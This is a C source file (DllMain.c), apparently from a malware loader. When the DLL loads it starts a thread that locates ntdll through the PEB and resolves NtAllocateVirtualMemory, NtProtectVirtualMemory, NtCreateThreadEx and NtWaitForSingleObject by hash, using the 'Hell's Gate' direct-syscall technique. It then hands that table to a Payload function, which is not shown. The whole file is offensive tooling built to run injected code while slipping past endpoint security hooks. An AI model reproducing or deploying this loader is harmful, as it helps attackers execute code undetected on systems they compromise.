// ===================== DllMain.c =====================
#include <Windows.h>
#include <stdio.h>
#include "Common.h"
#include "hellsgate.h"

DWORD WINAPI InitializeHellsGate(LPVOID lpParam) {

    // Get PEB via TEB
    PTEB pCurrentTeb = RtlGetThreadEnvironmentBlock();
    PPEB pCurrentPeb = pCurrentTeb->ProcessEnvironmentBlock;
    if (!pCurrentPeb || !pCurrentTeb || pCurrentPeb->OSMajorVersion != 0xA) {
        return 0x1;
    }

	// Find the base address of ntdll.dll in the PEB
    PLDR_DATA_TABLE_ENTRY pLdrDataEntry = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pCurrentPeb->Ldr->InMemoryOrderModuleList.Flink->Flink - 0x10);

    // Get Export Directory
    PIMAGE_EXPORT_DIRECTORY pImageExportDirectory = NULL;
    if (!GetImageExportDirectory(pLdrDataEntry->DllBase, &pImageExportDirectory) || pImageExportDirectory == NULL) {
        return 0x01;
    }

    VX_TABLE Table = { 0 };

    Table.NtAllocateVirtualMemory.dwHash = 0xf5bd373480a6b89b;
    Table.NtProtectVirtualMemory.dwHash = 0x858bcb1046fb6a37;
    Table.NtCreateThreadEx.dwHash = 0x64dc7db288c5015f;
    Table.NtWaitForSingleObject.dwHash = 0xc6a2fa174e551bcb;

    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtAllocateVirtualMemory);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtCreateThreadEx);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtProtectVirtualMemory);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtWaitForSingleObject);

    Payload(&Table);

    return 0x00;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
    case DLL_PROCESS_ATTACH:
        CreateThread(NULL, 0, InitializeHellsGate, NULL, 0, NULL);
        break;
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
